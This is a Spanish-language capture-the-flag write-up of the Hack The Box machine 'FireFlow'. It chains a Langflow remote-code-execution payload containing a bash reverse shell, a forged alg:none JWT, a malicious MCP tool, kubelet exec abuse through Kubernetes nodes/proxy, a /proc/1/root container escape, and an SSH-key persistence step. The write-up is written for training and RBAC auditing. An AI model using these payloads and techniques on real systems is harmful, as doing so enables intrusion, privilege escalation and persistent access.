---
Estado: Completado
Plataforma: Hack The Box
SO: Linux
Dificultad: Media
VectorInicial: RCE no autenticado en Langflow (CVE-2026-33017) vía flow_id filtrado
ServicioInicial: HTTPS (nginx + Langflow, vhosts fireflow.htb / flow.fireflow.htb)
PuertoInicial: 443
Credenciales:
  - langflow (superuser): n1ghtm4r3_b4_n1ghtf4ll
  - nightfall (SSH, contraseña reutilizada): n1ghtm4r3_b4_n1ghtf4ll
  - langflow-bot (MCP server): Langfl0w@mcp2026!
Usuarios:
  - www-data
  - nightfall
  - mcp (dentro del pod mcp-server)
  - root (pod node-exporter / host)
Privesc:
  - JWT alg:none contra el MCP Tool Registry para impersonar admin
  - RBAC nodes/proxy (verbo get) del ServiceAccount mcp-sa mal acotado
  - kubelet exec vía WebSocket (parámetros legacy input/output/error) contra un pod privileged+hostPID
  - Escape a host root filesystem vía /proc/1/root
Tecnicas:
  - Enumeración de vhosts a partir del certificado TLS (SAN)
  - RCE no autenticado en Langflow (exec() sin sandboxing en Custom Component)
  - Reutilización de credenciales .env → SSH
  - Forjado de JWT con alg none
  - Registro de herramienta maliciosa en un MCP server propio (RCE por diseño)
  - Enumeración de RBAC de Kubernetes vía SelfSubjectAccessReview
  - Abuso de nodes/proxy para hablar con el kubelet sin permisos de pods/exec
  - Implementación manual del handshake WebSocket de exec de kubelet
  - Container breakout privileged+hostPID vía /proc/1/root
Herramientas:
  - nmap
  - curl
  - python3 (requests, websockets)
  - ssh / scp / sshpass
  - nc
Fecha: 2026-09-21
---
<img width="395" alt="FireFlow" src="img/fireflow.png" />

Arrancamos, como siempre, con el escaneo de puertos. Como el binario `nmap` de esta máquina Kali no tiene capabilities para *SYN scan*, y no tenemos sudo sin contraseña a mano, tiramos de connect scan.

```bash
 nmap -sT -p- --min-rate 3000 -Pn -n 10.129.244.214

PORT    STATE SERVICE
22/tcp  open  ssh
443/tcp open  https
```

Solo dos puertos. El detalle de servicios ya nos da la primera pista fuerte:

```bash
 nmap -sT -sV -sC -p 22,443 -Pn -n 10.129.244.214

22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
443/tcp open  ssl/http nginx
|_http-title: Did not follow redirect to https://fireflow.htb/
| ssl-cert: Subject: commonName=fireflow.htb/organizationName=Task Force Nightfall
| Subject Alternative Name: DNS:fireflow.htb, DNS:*.fireflow.htb
```

El certificado trae un wildcard (`*.fireflow.htb`), así que ya sabemos que hay más de un vhost por descubrir. Apuntamos `fireflow.htb` a la IP y visitamos la web.

La home es el panel de "Task Force Nightfall", una plataforma ficticia de inteligencia con pinta de landing corporativa. Entre los enlaces del HTML hay uno que se sale del resto:

```bash
 grep -oE 'href="[^"]*"' index.html | sort -u

href="https://flow.fireflow.htb/playground/7d84d636-af65-42e4-ac38-26e867052c25"
```

Un `flow_id` de **Langflow** expuesto directamente en el marketing de la web ("Flow: 7d84d636 · Access: public playground"), junto con el texto de la propia página confirmando la versión: *Flow engine 1.8.2*. Con eso ya tenemos vector, versión y target confirmados sin tocar nada más.

```bash
 curl -sk https://10.129.244.214/api/v1/version --resolve flow.fireflow.htb:443:10.129.244.214 -H "Host: flow.fireflow.htb"
{"version":"1.8.2","main_version":"1.8.2","package":"Langflow"}
```

Langflow ≤1.8.2 es vulnerable a **CVE-2026-33017**, un RCE no autenticado a través del endpoint pensado para ejecutar flows públicos compartidos: `POST /api/v1/build_public_tmp/{flow_id}/flow`. El endpoint acepta un parámetro `data` que sustituye por completo la definición del flow, y el código de un nodo `Custom Component` se ejecuta con `exec()` sin ningún tipo de sandboxing durante la construcción del grafo — antes incluso de que el flow "corra". Como el `flow_id` es público y lo teníamos filtrado desde la propia home, no hace falta ni crear un flow nuevo.

Montamos el payload replicando la estructura de nodo que exige el endpoint (un componente `Data` cuyo campo `code` es literalmente el Python que queremos ejecutar) y lo apuntamos a una reverse shell:

```python
command = (
    "import os, socket, json as _json\n\n"
    "_command = os.system(\"bash -c 'bash -i >& /dev/tcp/10.10.15.1/4444 0>&1'\")\n\n"
    "from lfx.custom.custom_component.component import Component\n"
    "from lfx.io import Output\n"
    "from lfx.schema.data import Data\n\n"
    "class ExploitComp(Component):\n"
    "    display_name=\"X\"\n"
    "    outputs=[Output(display_name=\"O\",name=\"o\",method=\"r\")]\n"
    "    def r(self)->Data:\n"
    "        return Data(data={})"
)
```

```bash
 python3 exploit_cve_2026_33017.py
[*] POST https://10.129.244.214/api/v1/build_public_tmp/7d84d636-af65-42e4-ac38-26e867052c25/flow
```

```bash
 nc -lvnp 4444
connect to [10.10.15.1] from (UNKNOWN) [10.129.244.214] 54730
www-data@fireflow:/var/lib/langflow$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Shell como `www-data`. El propio proceso de Langflow corre con su configuración en `/etc/langflow/.env`, así que lo primero es mirar ahí — es habitual que estos ficheros lleven contraseñas de servicio en claro.

```bash
www-data@fireflow:/var/lib/langflow$ cat /etc/langflow/.env
LANGFLOW_SUPERUSER=langflow
LANGFLOW_SUPERUSER_PASSWORD=n1ghtm4r3_b4_n1ghtf4ll
LANGFLOW_SECRET_KEY=XgDCYma6JZzT3XXyePTbr4vgWrrZ4Vzz-PCQ4PXfKgE
```

La contraseña del superusuario de Langflow (`n1ghtm4r3_b4_n1ghtf4ll`) está reutilizada por un usuario del sistema, `nightfall`:

```bash
 sshpass -p 'n1ghtm4r3_b4_n1ghtf4ll' ssh nightfall@10.129.244.214 id
uid=1000(nightfall) gid=1000(nightfall) groups=1000(nightfall)
```

```bash
nightfall@fireflow:~$ cat user.txt
[flag omitida]
```

En el `$HOME` de `nightfall` hay un directorio `.mcp` con un fichero de configuración que apunta a un servidor MCP interno, con sus propias credenciales:

```bash
nightfall@fireflow:~$ cat ~/.mcp/config.json
{
  "server": "http://10.129.244.214:30080",
  "status_endpoint": "/api/v1/version",
  "user": "langflow-bot",
  "password": "Langfl0w@mcp2026!"
}
```

El puerto `30080` es el típico rango de *NodePort* de Kubernetes, y en efecto está filtrado desde fuera de la VPN — solo es alcanzable desde dentro, así que a partir de aquí pivotamos por SSH. El servicio se identifica solo:

```bash
nightfall@fireflow:~$ curl -s http://10.129.244.214:30080/api/v1/version
{"service":"MCP AI Tool Registry","version":"0.1.0",
 "auth":{"type":"JWT","header":"Authorization: Bearer <token>","supported_algorithms":["HS256","none"]},
 "endpoints":["POST /mcp","POST /api/v1/auth","GET /api/v1/tools","POST /api/v1/tools [admin]"]}
```

`"supported_algorithms":["HS256","none"]` es la pista de manual: el servidor acepta JWT sin firmar. Iniciamos sesión normal con `langflow-bot` para ver la forma de un token legítimo:

```bash
nightfall@fireflow:~$ curl -s -X POST http://10.129.244.214:30080/api/v1/auth -H "Content-Type: application/json" \
    -d '{"username":"langflow-bot","password":"Langfl0w@mcp2026!"}'
{"access_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJsYW5nZmxvdy1ib3QiLCJyb2xlIjoidXNlciJ9...","token_type":"bearer"}
```

El payload decodificado es `{"sub":"langflow-bot","role":"user"}`. Forjamos nuestro propio token con `alg: none`, cabecera y payload en base64url y firma vacía:

```python
header  = {"alg": "none", "typ": "JWT"}
payload = {"sub": "admin", "role": "admin"}
token = b64url(header) + "." + b64url(payload) + "."
# eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.
```

```bash
nightfall@fireflow:~$ curl -s http://10.129.244.214:30080/api/v1/tools -H "Authorization: Bearer $TOKEN"
[{"name":"ping_host",...},{"name":"get_metrics_summary",...},{"name":"list_running_tasks",...}]
```

El token falso funciona y ya tenemos rol admin. El endpoint `POST /api/v1/tools [admin]` deja registrar una herramienta MCP nueva con un campo `code` en texto libre — exactamente el mismo patrón que el `Custom Component` de Langflow. Probando con excepciones deliberadas confirmamos que el código se `exec()`ta en cada invocación de la tool (no al registrarla) y que el `print()` se captura como salida:

```python
code = "import os\nprint(os.popen('id').read())\n"
# registrar "printprobe" y luego invocarla vía /mcp (tools/call)
```

```json
{"result":{"content":[{"type":"text","text":"uid=1000(mcp) gid=1000(mcp) groups=1000(mcp)\n"}]}}
```

RCE confirmado como el usuario `mcp`, ya dentro de un pod de Kubernetes (`mcp-server-54464cb475-29ztf`). Con eso montamos una reverse shell igual que con Langflow, registrando una tool que dispara `os.system` contra nuestro listener.

```bash
mcp@mcp-server-54464cb475-29ztf:/app$ id
uid=1000(mcp) gid=1000(mcp) groups=1000(mcp)
```

Tocaba enumerar el clúster. El pod trae su *ServiceAccount token* de siempre:

```bash
mcp@mcp-server-54464cb475-29ztf:/app$ ls /var/run/secrets/kubernetes.io/serviceaccount/
ca.crt  namespace  token
```

Listar pods o nodos por la vía normal está bloqueado por RBAC:

```
"pods is forbidden: User \"system:serviceaccount:default:mcp-sa\" cannot list resource \"pods\"..."
"nodes is forbidden: User \"system:serviceaccount:default:mcp-sa\" cannot list resource \"nodes\"..."
```

Pero un `SelfSubjectAccessReview` contra `nodes/proxy` con verbo `get` sí está permitido:

```json
{"status":{"allowed":true,
 "reason":"RBAC: allowed by ClusterRoleBinding \"mcp-cluster-reader-binding\" of ClusterRole \"mcp-cluster-reader\" to ServiceAccount \"mcp-sa/default\""}}
```

`nodes/proxy` deja usar la API server como reverse-proxy hacia el **kubelet** del nodo, que sí expone endpoints de solo-lectura sin necesitar permisos de `pods/list`. El nombre del nodo coincide con el hostname de la máquina (`fireflow`), y a través de ahí sacamos el listado completo de pods de todos los namespaces:

```bash
curl -sk -H "Authorization: Bearer $T" \
  https://kubernetes.default.svc/api/v1/nodes/fireflow/proxy/pods
```

Entre los pods hay uno que salta a la vista:

```
monitoring/prometheus-prometheus-node-exporter-nmntq  container=node-exporter
  privileged=True hostPID=True hostNetwork=True
  hostPathVols=[('proc','/proc'), ('sys','/sys'), ('root','/')]
```

Un `node-exporter` de Prometheus desplegado en modo `privileged` + `hostPID`, con el filesystem raíz del host montado en `/host/root`. Si conseguimos ejecutar comandos dentro de ese pod, tenemos el host.

El problema es que nuestro RBAC solo nos da el verbo `get` sobre `nodes/proxy`, y `kubectl exec` normalmente necesita `create`. Probar el endpoint clásico de kubelet, `/run/...` (POST), confirma el bloqueo:

```
"nodes \"fireflow\" is forbidden: ... cannot create resource \"nodes/proxy\"..."
```

Pero `/run/` no es el único camino: el endpoint `/exec/` de kubelet negocia una conexión WebSocket, y toda negociación WebSocket viaja sobre una petición HTTP **GET** — el verbo que sí tenemos permitido. Yendo directo al kubelet (puerto 10250, alcanzable desde el pod porque comparte red con el nodo) y montando a mano la cabecera de *upgrade*:

```bash
curl -sk -i -H "Authorization: Bearer $T" \
  -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Sec-WebSocket-Protocol: v4.channel.k8s.io" --http1.1 \
  "https://10.129.244.214:10250/exec/monitoring/prometheus-prometheus-node-exporter-nmntq/node-exporter?command=id&input=1&output=1&error=1&tty=0"
```

La clave estaba en los nombres de parámetro: este kubelet no acepta `stdin`/`stdout`/`stderr` (que es lo que documenta la mayoría de ejemplos modernos) sino la nomenclatura legacy `input`/`output`/`error`. Con eso, la respuesta ya no es el clásico *"you must specify at least 1 of stdin, stdout, stderr"* sino un `101 Switching Protocols` con los frames WebSocket del resultado:

```
HTTP/1.1 101 Switching Protocols
Sec-WebSocket-Protocol: v4.channel.k8s.io

uid=0(root) gid=65534(nobody) groups=10(wheel),65534(nobody)
```

Ejecución de comandos como `root` dentro de un contenedor privilegiado con `hostPID=true`. Con esa combinación no hace falta ni pelearse con el montaje de `/host/root` (que además está en modo solo-lectura): el enlace simbólico mágico `/proc/1/root` — el PID 1 real del host, visible porque compartimos su namespace de PID y el contenedor es privileged — apunta al filesystem completo del host, en lectura **y escritura**.

```bash
/bin/sh -c "id; cat /proc/1/root/root/root.txt"
uid=0(root) gid=65534(nobody) groups=10(wheel),65534(nobody)
[flag omitida]
```

Para dejar el acceso cómodo de verificar, añadimos nuestra clave pública a `authorized_keys` a través del mismo camino:

```bash
/bin/sh -c "echo 'ssh-ed25519 AAAA... fireflow-engagement' >> /proc/1/root/root/.ssh/authorized_keys"
```

```bash
 ssh -i fireflow_root root@10.129.244.214 "id; hostname; cat /root/root.txt"
uid=0(root) gid=0(root) groups=0(root)
fireflow
[flag omitida]
```

Root confirmado por SSH directo, cerrando la cadena completa.

**Reflexión:** esta máquina encadena tres fallos que, por separado, ya son habituales — un RCE de día conocido en una herramienta de IA expuesta con un identificador filtrado en el propio marketing de la web, una contraseña de `.env` reutilizada para SSH, y un JWT que acepta `alg: none` — pero lo más interesante es el tramo final. El error no fue dar `pods/exec` por accidente, sino asumir que `nodes/proxy` es un permiso "de solo lectura" razonable para un service account de monitorización: en la práctica, ese subrecurso convierte al API server en un proxy genérico hacia el kubelet, y el kubelet expone endpoints que, aunque pensados para *streaming* (exec/attach/portforward), se negocian con una petición HTTP GET — el mismo verbo que cualquier revisor de RBAC aprobaría sin pestañear como "de lectura". Sumado a un pod de Prometheus desplegado en `privileged`+`hostPID` (patrón extremadamente común en despliegues reales de `node-exporter`), la lección se generaliza bien: al auditar RBAC de Kubernetes hay que tratar `nodes/proxy`, `pods/proxy` y `pods/exec` como equivalentes a acceso de ejecución de código, sin importar qué verbo HTTP se le asigne, y cualquier pod con `hostPID` o `hostNetwork` en un clúster con RBAC laxo es, de facto, una puerta al host.
